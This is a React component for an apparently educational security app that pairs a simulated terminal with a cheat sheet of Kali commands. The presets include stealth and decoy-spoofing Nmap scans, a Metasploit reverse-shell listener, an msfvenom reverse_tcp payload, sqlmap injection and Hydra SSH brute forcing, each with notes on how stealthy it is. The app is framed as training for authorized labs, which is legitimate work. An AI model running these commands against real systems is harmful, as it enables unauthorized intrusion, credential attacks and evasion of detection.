import React, { useState } from 'react';
import {
  Terminal as TerminalIcon,
  Copy,
  Check,
  Play,
  Send,
  HelpCircle,
  Shield,
  Layers,
  ChevronRight,
  Filter,
} from 'lucide-react';

interface TerminalModuleProps {
  onSendToChat: (query: string) => void;
}

interface CommandPreset {
  id: string;
  tool: string;
  category: string;
  name: string;
  command: string;
  description: string;
  stealthLevel: 'Loud' | 'Moderate' | 'Stealth';
  explanation: string;
}

export const TerminalModule: React.FC<TerminalModuleProps> = ({ onSendToChat }) => {
  const [selectedTool, setSelectedTool] = useState<string>('all');
  const [copiedId, setCopiedId] = useState<string | null>(null);
  const [terminalInput, setTerminalInput] = useState('');
  const [history, setHistory] = useState<
    { command: string; output: string; time: string }[]
  >([
    {
      command: 'predator --status',
      output:
        '[*] PREDATOR TACTICAL SYSTEM v3.1 ACTIVE\n[+] Kali Linux Tools Engine: INITIALIZED\n[+] Defensive Rules Engine: ARMED\n[+] White Hat Compliance: STRICTLY ENFORCED\nType a security command or select from the offensive toolkit below.',
      time: '10:00:01',
    },
  ]);

  const commandPresets: CommandPreset[] = [
    {
      id: 'nmap-syn',
      tool: 'Nmap',
      category: 'Reconnaissance',
      name: 'Stealth SYN Scan with OS & Services',
      command: 'nmap -sS -sV -O -T4 -p- 192.168.1.50',
      description: 'Half-open SYN scan across all 65,535 ports with OS and service banners.',
      stealthLevel: 'Moderate',
      explanation:
        '-sS sends SYN without completing 3-way handshake (leaves less application-layer logs). -sV interrogates open ports for version info. -p- scans full port range.',
    },
    {
      id: 'nmap-vuln',
      tool: 'Nmap',
      category: 'Vulnerability Assessment',
      name: 'NSE Vulnerability Audit Script',
      command: 'nmap -sV --script vuln 192.168.1.50',
      description: 'Executes Nmap Scripting Engine (NSE) vulnerability categories against target.',
      stealthLevel: 'Loud',
      explanation:
        'Triggers known vulnerability checks against listening services. Highly detectable by SIEM and IDS due to signature matches.',
    },
    {
      id: 'nmap-decoy',
      tool: 'Nmap',
      category: 'Evasion & Stealth',
      name: 'Decoy Spoofing Scan',
      command: 'nmap -sS -D RND:10,ME -g 53 192.168.1.50',
      description: 'Obfuscates real origin IP by interspersing 10 random decoy IP addresses with source port 53 (DNS).',
      stealthLevel: 'Stealth',
      explanation:
        'Spoofs 10 fake IP addresses mixed with your real IP. Network firewalls see simultaneous probes from 11 different nodes.',
    },
    {
      id: 'msf-handler',
      tool: 'Metasploit',
      category: 'Exploitation / Staging',
      name: 'Multi-Handler Listener Setup',
      command:
        'msfconsole -q -x "use exploit/multi/handler; set PAYLOAD linux/x64/meterpreter/reverse_tcp; set LHOST 10.10.14.5; set LPORT 4444; run"',
      description: 'Instantiates a dedicated listener to catch incoming staged reverse shell connections.',
      stealthLevel: 'Moderate',
      explanation:
        'Binds Metasploit to local port 4444 awaiting inbound staging. Essential for post-exploitation demonstration in authorized lab VMs.',
    },
    {
      id: 'msfvenom-elf',
      tool: 'Metasploit',
      category: 'Payload Generation',
      name: 'Safe Staged Linux X64 Payload',
      command:
        'msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=4444 -f elf -o lab_payload.elf',
      description: 'Compiles a 64-bit ELF reverse TCP binary for authorized target assessment.',
      stealthLevel: 'Loud',
      explanation:
        'Produces standard unencoded ELF. Readily detected by ClamAV and EDR. In ethical tests, used to benchmark AV detection rates.',
    },
    {
      id: 'sqlmap-batch',
      tool: 'SQLmap',
      category: 'Web App Security',
      name: 'Automated SQL Injection Detection',
      command:
        'sqlmap -u "https://target-lab.internal/item.php?id=1" --batch --banner --current-db --risk=1 --level=2',
      description: 'Automates testing for boolean-based, error-based, union-based, and time-based SQLi.',
      stealthLevel: 'Loud',
      explanation:
        'Injects test payloads into URL parameter "id". --batch accepts default prompts, --risk=1 limits invasive write attempts.',
    },
    {
      id: 'wireshark-cred',
      tool: 'Wireshark',
      category: 'Traffic Analysis',
      name: 'Cleartext Credential Filter',
      command:
        'tshark -r capture.pcap -Y \'http.request.method == "POST" && http contains "password"\' -T fields -e ip.src -e ip.dst -e http.file_data',
      description: 'Filters PCAP for unencrypted HTTP POST bodies containing plaintext password submissions.',
      stealthLevel: 'Stealth',
      explanation:
        'Passive traffic analysis. Inspects captured packets without transmitting a single probe to the wire.',
    },
    {
      id: 'gobuster-dir',
      tool: 'Gobuster',
      category: 'Content Discovery',
      name: 'Web Directory & Extension Brute Force',
      command:
        'gobuster dir -u http://192.168.1.50 -w /usr/share/wordlists/dirb/common.txt -x php,html,txt,bak,json -t 30',
      description: 'Enumerates hidden files, backup files, and administrative endpoints on a web server.',
      stealthLevel: 'Loud',
      explanation:
        'Floods the web server with 30 threads of HTTP GET/HEAD requests. Readily flagged in web server access logs (HTTP 404 flood).',
    },
    {
      id: 'hydra-ssh',
      tool: 'Hydra',
      category: 'Credential Testing',
      name: 'Authorized SSH Password Audit',
      command: 'hydra -l admin -P passwords.txt -t 4 -f -vV 192.168.1.50 ssh',
      description: 'Verifies password strength against default accounts on an authorized SSH daemon.',
      stealthLevel: 'Loud',
      explanation:
        'Performs dictionary attacks with 4 worker threads. Blue teams detect this via `pam_unix(sshd:auth): authentication failure` spikes in `/var/log/auth.log`.',
    },
  ];

  const tools = ['all', 'Nmap', 'Metasploit', 'SQLmap', 'Wireshark', 'Gobuster', 'Hydra'];

  const filteredPresets =
    selectedTool === 'all'
      ? commandPresets
      : commandPresets.filter((p) => p.tool.toLowerCase() === selectedTool.toLowerCase());

  const handleCopy = (id: string, text: string) => {
    navigator.clipboard.writeText(text);
    setCopiedId(id);
    setTimeout(() => setCopiedId(null), 2000);
  };

  const handleRunSimulated = (cmd: string) => {
    const timeStr = new Date().toLocaleTimeString([], {
      hour: '2-digit',
      minute: '2-digit',
      second: '2-digit',
    });

    let simulatedOutput = '';
    const clean = cmd.trim().toLowerCase();

    if (clean.startsWith('nmap')) {
      simulatedOutput = `Starting Nmap 7.94 ( https://nmap.org ) at ${timeStr} UTC\nNmap scan report for target (192.168.1.50)\nHost is up (0.00042s latency).\nNot shown: 65532 closed tcp ports (reset)\nPORT     STATE SERVICE VERSION\n22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.6 (Ubuntu Linux; protocol 2.0)\n80/tcp   open  http    Apache httpd 2.4.52 ((Ubuntu))\n3306/tcp open  mysql   MySQL 8.0.36-0ubuntu0.22.04.1\n\nNmap done: 1 IP address (1 host up) scanned in 4.12 seconds`;
    } else if (clean.startsWith('sqlmap')) {
      simulatedOutput = `[*] starting @ ${timeStr}\n[INFO] testing connection to target url\n[INFO] checking if parameter 'id' is dynamic\n[INFO] confirming parameter 'id' is injectable\n[+] parameter 'id' is vulnerable: Type: boolean-based blind / error-based\n[INFO] back-end DBMS: MySQL >= 5.6\ncurrent database: 'app_production'`;
    } else if (clean.startsWith('msfconsole') || clean.startsWith('msfvenom')) {
      simulatedOutput = `[*] Processing command sequence...\n[+] Payload successfully configured\n[*] Started reverse TCP handler on 10.10.14.5:4444\n[*] Awaiting incoming staging connection... (Listening)`;
    } else if (clean.startsWith('gobuster')) {
      simulatedOutput = `===============================================================\nGobuster v3.6 - Directory Enumeration Mode\n===============================================================\n/admin                (Status: 301) [Size: 178] [--> /admin/]\n/config.bak           (Status: 200) [Size: 1042]\n/api                  (Status: 200) [Size: 45]\n/login.php            (Status: 200) [Size: 2480]\n===============================================================`;
    } else {
      simulatedOutput = `[+] Executing command: ${cmd}\n[*] Command parsed by Predator Terminal.\n[*] In an active audit engagement, monitor SIEM telemetry for alerts.`;
    }

    setHistory((prev) => [
      ...prev,
      { command: cmd, output: simulatedOutput, time: timeStr },
    ]);
  };

  const handleManualSubmit = (e: React.FormEvent) => {
    e.preventDefault();
    if (!terminalInput.trim()) return;
    handleRunSimulated(terminalInput);
    setTerminalInput('');
  };

  return (
    <div className="flex-1 flex flex-col h-full overflow-hidden bg-[#050505]">
      {/* Top Banner */}
      <div className="border-b border-[#1a1a1a] bg-[#0c0c0c] px-6 py-4 flex flex-wrap items-center justify-between gap-4">
        <div>
          <div className="flex items-center gap-2">
            <TerminalIcon className="h-5 w-5 text-[#00ff41]" />
            <h2 className="font-mono text-base font-bold text-neutral-100 tracking-wider">
              OFFENSIVE TOOLKIT & TERMINAL COMMANDS
            </h2>
          </div>
          <p className="font-mono text-xs text-neutral-400 mt-0.5">
            Verified Kali Linux CLI syntax, flag analysis, and stealth telemetry for ethical operations.
          </p>
        </div>

        {/* Filter buttons */}
        <div className="flex flex-wrap items-center gap-1.5 bg-[#080808] border border-[#1a1a1a] p-1 rounded-lg">
          <Filter className="h-3.5 w-3.5 text-neutral-500 ml-1.5 mr-0.5" />
          {tools.map((t) => (
            <button
              key={t}
              onClick={() => setSelectedTool(t)}
              className={`px-2.5 py-1 rounded font-mono text-xs uppercase transition-colors ${
                selectedTool === t
                  ? 'bg-[#00ff41]/20 text-[#00ff41] font-bold border border-[#00ff41]/40'
                  : 'text-neutral-400 hover:text-neutral-200'
              }`}
            >
              {t}
            </button>
          ))}
        </div>
      </div>

      <div className="flex-1 grid grid-cols-1 lg:grid-cols-12 overflow-hidden">
        {/* Left: Terminal Console Simulator */}
        <div className="lg:col-span-6 border-b lg:border-b-0 lg:border-r border-[#1a1a1a] flex flex-col bg-[#070707] overflow-hidden">
          <div className="flex items-center justify-between border-b border-[#1a1a1a] bg-[#0b0b0b] px-4 py-2 font-mono text-xs text-neutral-400">
            <div className="flex items-center gap-2">
              <span className="h-2.5 w-2.5 rounded-full bg-red-500/80 inline-block"></span>
              <span className="h-2.5 w-2.5 rounded-full bg-amber-500/80 inline-block"></span>
              <span className="h-2.5 w-2.5 rounded-full bg-green-500/80 inline-block"></span>
              <span className="text-neutral-300 ml-2 font-semibold">
                root@predator: ~ (kali-cli)
              </span>
            </div>
            <button
              onClick={() => setHistory([])}
              className="hover:text-neutral-200 transition-colors text-[11px]"
            >
              Clear Buffer
            </button>
          </div>

          {/* Terminal output log */}
          <div className="flex-1 overflow-y-auto p-4 font-mono text-xs space-y-3">
            {history.map((h, i) => (
              <div key={i} className="space-y-1">
                <div className="flex items-center gap-2 text-neutral-400">
                  <span className="text-neutral-600">[{h.time}]</span>
                  <span className="text-[#00ff41] font-bold">root@predator:~#</span>
                  <span className="text-neutral-100">{h.command}</span>
                </div>
                <pre className="text-neutral-300 bg-[#0d0d0d] border border-[#191919] p-2.5 rounded text-[11px] whitespace-pre-wrap font-mono leading-relaxed">
                  {h.output}
                </pre>
              </div>
            ))}
          </div>

          {/* Terminal input bar */}
          <form
            onSubmit={handleManualSubmit}
            className="border-t border-[#1a1a1a] bg-[#090909] p-3 flex items-center gap-2"
          >
            <span className="font-mono text-xs text-[#00ff41] font-bold shrink-0">
              #&gt;
            </span>
            <input
              type="text"
              value={terminalInput}
              onChange={(e) => setTerminalInput(e.target.value)}
              placeholder="e.g. nmap -sS -p 80,443 target.com, or type any command..."
              className="flex-1 bg-transparent font-mono text-xs text-neutral-200 focus:outline-none placeholder:text-neutral-600"
            />
            <button
              type="submit"
              className="rounded bg-[#00ff41]/20 border border-[#00ff41]/50 px-3 py-1 font-mono text-xs font-bold text-[#00ff41] hover:bg-[#00ff41]/30 transition-colors"
            >
              EXECUTE
            </button>
          </form>
        </div>

        {/* Right: Tactical Command Presets & Deep Breakdown */}
        <div className="lg:col-span-6 overflow-y-auto p-4 space-y-4 bg-[#050505]">
          <div className="flex items-center justify-between">
            <span className="font-mono text-xs font-semibold text-neutral-400 uppercase tracking-wider">
              Curated Offensive Cheatsheets ({filteredPresets.length})
            </span>
            <span className="font-mono text-[11px] text-neutral-500">
              Click &quot;Analyze&quot; to brief with Predator
            </span>
          </div>

          <div className="space-y-3">
            {filteredPresets.map((preset) => (
              <div
                key={preset.id}
                className="rounded-lg border border-[#1a1a1a] bg-[#0c0c0c] p-3.5 transition-all hover:border-[#00ff41]/40 hover:bg-[#0e0e0e]"
              >
                <div className="flex items-start justify-between gap-2">
                  <div>
                    <div className="flex items-center gap-2">
                      <span className="rounded bg-[#00ff41]/10 border border-[#00ff41]/30 px-1.5 py-0.5 font-mono text-[10px] font-bold text-[#00ff41]">
                        {preset.tool}
                      </span>
                      <span className="font-mono text-xs font-bold text-neutral-200">
                        {preset.name}
                      </span>
                    </div>
                    <p className="font-mono text-[11px] text-neutral-400 mt-1">
                      {preset.description}
                    </p>
                  </div>

                  <span
                    className={`font-mono text-[10px] px-2 py-0.5 rounded border uppercase shrink-0 font-bold ${
                      preset.stealthLevel === 'Stealth'
                        ? 'border-emerald-500/40 bg-emerald-950/40 text-emerald-400'
                        : preset.stealthLevel === 'Moderate'
                        ? 'border-amber-500/40 bg-amber-950/40 text-amber-400'
                        : 'border-red-500/40 bg-red-950/40 text-red-400'
                    }`}
                  >
                    {preset.stealthLevel}
                  </span>
                </div>

                {/* Command box */}
                <div className="mt-2.5 flex items-center justify-between rounded border border-[#222] bg-[#050505] px-3 py-2">
                  <code className="font-mono text-xs text-[#00ff41] truncate pr-2">
                    {preset.command}
                  </code>
                  <div className="flex items-center gap-1.5 shrink-0">
                    <button
                      onClick={() => handleCopy(preset.id, preset.command)}
                      className="rounded p-1 text-neutral-400 hover:text-white transition-colors"
                      title="Copy command"
                    >
                      {copiedId === preset.id ? (
                        <Check className="h-3.5 w-3.5 text-[#00ff41]" />
                      ) : (
                        <Copy className="h-3.5 w-3.5" />
                      )}
                    </button>
                    <button
                      onClick={() => handleRunSimulated(preset.command)}
                      className="rounded p-1 text-neutral-400 hover:text-[#00ff41] transition-colors"
                      title="Run in simulator terminal"
                    >
                      <Play className="h-3.5 w-3.5" />
                    </button>
                  </div>
                </div>

                {/* Flag Breakdown */}
                <div className="mt-2 text-[11px] font-mono text-neutral-400 bg-[#070707] p-2 rounded border border-[#161616]">
                  <span className="text-[#00ff41] font-semibold">Flag Breakdown: </span>
                  {preset.explanation}
                </div>

                {/* Send to chat button */}
                <div className="mt-2 flex justify-end">
                  <button
                    onClick={() =>
                      onSendToChat(
                        `Explain the security nuances, SIEM detection risks, and defensive evasion mechanics of this command: \`${preset.command}\`. Provide both English and Bangla context.`
                      )
                    }
                    className="flex items-center gap-1 font-mono text-[11px] text-neutral-400 hover:text-[#00ff41] transition-colors"
                  >
                    <span>Analyze with Predator AI</span>
                    <Send className="h-3 w-3" />
                  </button>
                </div>
              </div>
            ))}
          </div>
        </div>
      </div>
    </div>
  );
};
